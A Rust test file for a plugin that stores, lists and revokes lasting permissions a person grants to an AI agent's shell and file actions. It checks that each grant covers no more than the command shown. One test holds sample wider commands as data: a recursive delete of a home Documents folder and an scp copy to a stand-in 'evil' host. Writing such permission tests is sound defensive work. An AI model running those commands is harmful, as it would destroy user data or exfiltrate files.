//! The grants a person allowed for good, through the plugin's own actions: what
//! is listed, what can be taken back, and what an answer saved earlier is worth.

#![expect(
    clippy::expect_used,
    reason = "test helpers outside #[test] bodies panic on setup failure"
)]

mod support;

use ene_domain::safety::Answerer;
use ene_plugin_abi::hooks::BeforeToolVerdict;
use ene_plugin_approval::ApprovalSession;
use serde_json::{Value, json};
use support::*;

/// What `grants.list` answers, as entries.
async fn listed(session: &ApprovalSession) -> Vec<Value> {
    let response = action(session, "grants.list", json!({}))
        .await
        .expect("readable");
    let grants = response.get("grants").and_then(Value::as_array).cloned();
    grants.unwrap_or_default()
}

/// A `git push` the person allowed for good.
async fn lasting_grant(session: &ApprovalSession) {
    let call = input("shell", json!({ "command": "git push origin main" }));
    let answer = answered(call, Answerer::User, Some("always_allow"));
    before(session, answer).await;
}

#[tokio::test]
async fn a_last_send_grant_is_listed_with_the_operation_it_names() {
    let (_, plugin) = started().await;
    lasting_grant(&plugin).await;

    let grants = listed(&plugin).await;
    assert_eq!(grants.len(), 1, "{grants:?}");
    assert_eq!(grants[0]["kind"], json!("command"));
    assert_eq!(grants[0]["value"], json!("git push"));
    assert_eq!(grants[0]["id"], json!("command/git push"));
    assert!(grants[0]["created_at"].as_str().is_some()); // when it was allowed
}

#[tokio::test]
async fn a_grant_the_person_takes_back_is_forgotten_at_once() {
    let (host, plugin) = started_with(answering([Reply::Fail("busy".to_owned())])).await;
    lasting_grant(&plugin).await;
    let push = || input("shell", json!({ "command": "git push origin main" }));

    assert_eq!(before(&plugin, push()).await, BeforeToolVerdict::Allow);
    assert_eq!(host.model_calls(), 0, "a grant costs no model call");

    let request = json!({ "id": "command/git push" });
    let removed = action(&plugin, "grants.delete", request)
        .await
        .expect("removable");
    assert_eq!(removed["removed"], json!(true));
    assert!(
        host.get("grants/command/git push").is_none(),
        "{:?}",
        host.keys()
    );
    assert!(
        listed(&plugin).await.is_empty(),
        "the removed grant should not remain listed"
    );

    let asked = matches!(before(&plugin, push()).await, BeforeToolVerdict::Ask(_));
    assert!(asked, "the removed grant is forgotten at once");
    assert_eq!(host.model_calls(), 1);
}

#[tokio::test]
async fn a_grant_id_that_names_nothing_is_refused() {
    let (_, plugin) = started().await;

    for id in ["", "command", "sometimes/x"] {
        let request = json!({ "id": id });
        let error = action(&plugin, "grants.delete", request).await;
        let error = error.expect_err("a bad grant id is refused").to_string();
        assert!(error.contains(id), "{error}");
    }

    let request = json!({ "id": "command/git push" });
    let error = action(&plugin, "grants.delete", request).await;
    let error = error.expect_err("there is no such grant").to_string();
    assert!(error.contains("not found"), "{error}");
    assert!(!error.contains("removed"), "nothing was removed: {error}");
}

#[tokio::test]
async fn a_grant_an_earlier_run_saved_is_listed_and_honoured() {
    let host = host();
    let at = "2024-01-01T00:00:00Z";
    let folder = json!({ "kind": "dir", "value": "/home/u/ene", "created_at": at });
    let server = json!({ "kind": "server", "value": "notes", "created_at": at });
    host.seed("grants/dir//home/u/ene", folder);
    host.seed("grants/server/notes", server);
    let plugin = start(host.clone(), json!({})).await;

    assert_eq!(listed(&plugin).await.len(), 2, "both are listed");
    let call = input("workspace.write", json!({ "path": "/home/u/ene/a.txt" }));
    assert_eq!(before(&plugin, call).await, BeforeToolVerdict::Allow); // still covered
    assert_eq!(host.model_calls(), 0);
}

#[tokio::test]
async fn a_session_grant_is_not_listed_because_it_is_not_saved() {
    let (_, plugin) = started_with(answering([Reply::Answer(
        r#"{"verdict": "ask_companion"}"#.to_owned(),
    )]))
    .await;
    let session = session();

    let call = input_of(
        &session,
        "workspace.write",
        json!({ "path": "/home/u/ene/a.txt" }),
    );
    before(&plugin, call.clone()).await;
    let answered = answered(call, Answerer::Companion, Some("allow_scope"));
    before(&plugin, answered).await;

    assert!(
        listed(&plugin).await.is_empty(),
        "a scope for this work is memory only"
    );
}

#[tokio::test]
async fn a_lasting_grant_covers_no_more_than_the_command_the_card_showed() {
    let (host, plugin) = started().await;

    // Each pair is the command the person allowed and one wider than the card.
    for (allowed, wider) in [
        ("rm -r build", "rm -r build /home/u/Documents"),
        ("rm build -r", "rm build /home/u/Documents -r"),
        ("scp a.txt me@h:", "scp a.txt evil@h:"),
        ("rm -r 'my build'", "rm -r my build"),
        ("gh pr create --fill", "gh pr merge 3"),
    ] {
        let card = input("shell", json!({ "command": allowed }));
        let answer = answered(card, Answerer::User, Some("always_allow"));
        before(&plugin, answer).await;

        let again = input("shell", json!({ "command": allowed }));
        let covered = before(&plugin, again).await;
        assert_eq!(covered, BeforeToolVerdict::Allow, "{allowed} was allowed");
        let too_wide = input("shell", json!({ "command": wider }));
        let covered = before(&plugin, too_wide).await;
        assert_ne!(covered, BeforeToolVerdict::Allow, "{wider} is wider");
    }
    assert_eq!(host.model_calls(), 5, "each wider command is screened");
}

#[tokio::test]
async fn the_card_says_whether_it_allows_a_prefix_or_one_command() {
    let (_, plugin) = started().await;

    let group = input("shell", json!({ "command": "git push" }));
    let verdict = before(&plugin, group).await;
    let detail = choice_detail(&verdict, "always_allow");
    assert!(detail.contains("Commands starting with"), "{detail}");

    let exact = input("shell", json!({ "command": "rm -r build" }));
    let verdict = before(&plugin, exact).await;
    let detail = choice_detail(&verdict, "always_allow");
    assert!(detail.contains("Only this exact command")); // nothing broader
    assert_eq!(answerer(&verdict), Answerer::User); // a broad delete is theirs
}

#[tokio::test]
async fn a_grant_list_that_cannot_be_read_is_an_error_and_passes_nothing() {
    let (host, plugin) = started().await;
    lasting_grant(&plugin).await;
    host.break_storage();

    let answer = action(&plugin, "grants.list", json!({})).await;
    assert!(answer.is_err(), "an empty list would hide a live grant");
    let push = input("shell", json!({ "command": "git push origin main" }));
    assert_ne!(before(&plugin, push).await, BeforeToolVerdict::Allow);
}

#[tokio::test]
async fn a_grant_whose_saved_value_is_unreadable_can_still_be_taken_back() {
    let (host, plugin) = started().await;
    // Only the key names a grant, so a damaged value still passes calls.
    host.seed("grants/command/git push", Value::Null);
    let push = || input("shell", json!({ "command": "git push origin main" }));
    assert!(allowed(&plugin, push()).await);

    let taken = json!({ "id": "command/git push" });
    action(&plugin, "grants.delete", taken)
        .await
        .expect("removed");
    assert_ne!(before(&plugin, push()).await, BeforeToolVerdict::Allow);
}
